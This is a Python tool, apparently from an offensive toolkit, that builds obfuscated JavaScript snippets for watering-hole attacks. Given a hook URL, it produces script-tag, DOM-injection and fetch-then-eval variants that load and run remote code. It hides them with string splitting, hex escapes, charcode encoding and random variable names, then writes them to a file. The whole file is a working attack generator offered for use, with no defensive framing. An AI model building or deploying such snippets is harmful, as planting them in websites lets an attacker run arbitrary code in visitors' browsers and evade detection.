import asyncio
import hashlib
import os
import random
import string


VARIANTS = ("script_tag", "dom", "xhr")


class WateringHoleBuilder:

    def _rand_var(self, length: int = 1) -> str:
        return random.choice(string.ascii_lowercase) + "".join(
            random.choices(string.ascii_lowercase + string.digits, k=length - 1)
        )

    def _charcode(self, s: str) -> str:
        return f"String.fromCharCode({','.join(str(ord(c)) for c in s)})"

    def _hex_url(self, url: str) -> str:
        parts = []
        i = 0
        while i < len(url):
            chunk = url[i : i + 4]
            parts.append(
                "".join(f"\\x{ord(c):02x}" for c in chunk)
            )
            i += 4
        return '"' + "".join(parts) + '"'

    def _concat_url(self, url: str) -> str:
        mid = len(url) // 2
        return f'"{url[:mid]}"+"{url[mid:]}"'

    def _generate_script_tag(self, hook_url: str, level: int) -> str:
        if level == 0:
            return f"document.write('<scr'+'ipt src=\"{hook_url}\"></scr'+'ipt>')"
        elif level == 1:
            return f"document.write('<scr'+'ipt src=\"'+{self._concat_url(hook_url)}+'\"></scr'+'ipt>')"
        else:
            v = self._rand_var(2)
            return (
                f"(function(){{{v}={self._hex_url(hook_url)};"
                f"document.write('<scr'+'ipt src=\"'+{v}+'\"></scr'+'ipt>')}})()"
            )

    def _generate_dom(self, hook_url: str, level: int) -> str:
        if level == 0:
            return f"s=document.createElement('script');s.src='{hook_url}';document.body.appendChild(s)"
        elif level == 1:
            return (
                f"(s=document.createElement('script')).src={self._concat_url(hook_url)},"
                f"document.body.appendChild(s)"
            )
        else:
            v1 = self._rand_var(2)
            v2 = self._rand_var(2)
            return (
                f"(function(){{{v1}=document.createElement({self._charcode('script')});"
                f"{v1}.src={self._hex_url(hook_url)};"
                f"document.body.appendChild({v1})}})()"
            )

    def _generate_xhr(self, hook_url: str, level: int) -> str:
        if level == 0:
            return f"fetch('{hook_url}').then(r=>r.text()).then(eval)"
        elif level == 1:
            return f"fetch({self._concat_url(hook_url)}).then(r=>r.text()).then(eval)"
        else:
            v = self._rand_var(2)
            return (
                f"(function(){{{v}={self._hex_url(hook_url)};"
                f"fetch({v}).then(function(r){{return r.text()}}).then(Function('return eval')())}})()"
            )

    def generate_snippet(self, hook_url: str, variant: str, level: int) -> str:
        generators = {
            "script_tag": self._generate_script_tag,
            "dom": self._generate_dom,
            "xhr": self._generate_xhr,
        }
        gen = generators.get(variant)
        if gen is None:
            raise ValueError(f"Unknown variant: {variant}. Choose from: {', '.join(VARIANTS)}")
        return gen(hook_url, level)

    async def build(
        self,
        hook_url: str,
        output_dir: str,
        options: dict | None = None,
    ) -> dict:
        options = options or {}
        variant = options.get("variant", "all")
        level = options.get("obfuscation_level", 0)
        filename = options.get("filename", "snippets.js")

        variants_to_build = list(VARIANTS) if variant == "all" else [variant]
        snippets: dict[str, str] = {}
        sizes: list[int] = []

        for v in variants_to_build:
            snippet = self.generate_snippet(hook_url, v, level)
            snippets[v] = snippet
            sizes.append(len(snippet.encode()))

        lines: list[str] = []
        for v, snippet in snippets.items():
            byte_count = len(snippet.encode())
            lines.append(f"// --- {v} ({byte_count} bytes) ---")
            lines.append(snippet)
            lines.append("")

        output_content = "\n".join(lines)

        os.makedirs(output_dir, exist_ok=True)
        output_path = os.path.join(output_dir, filename)
        with open(output_path, "w", encoding="utf-8") as f:
            f.write(output_content)

        return {
            "output": output_path,
            "hook_url": hook_url,
            "variant_count": len(snippets),
            "variants": list(snippets.keys()),
            "obfuscation_level": level,
            "min_size": min(sizes),
            "max_size": max(sizes),
            "hash": hashlib.sha256(output_content.encode()).hexdigest()[:16],
        }


async def main():
    import sys

    if len(sys.argv) < 2:
        print(f"Usage: {sys.argv[0]} <hook_url> [output_dir] [variant]")
        sys.exit(1)

    hook_url = sys.argv[1]
    output_dir = sys.argv[2] if len(sys.argv) > 2 else "./watering_output"
    variant = sys.argv[3] if len(sys.argv) > 3 else "all"

    builder = WateringHoleBuilder()
    result = await builder.build(hook_url, output_dir, {"variant": variant})
    print(f"[+] Watering hole snippets generated: {result['output']}")
    print(f"    Variants: {', '.join(result['variants'])}")
    print(f"    Size range: {result['min_size']}-{result['max_size']} bytes")
    print(f"    Hash: {result['hash']}")


if __name__ == "__main__":
    asyncio.run(main())
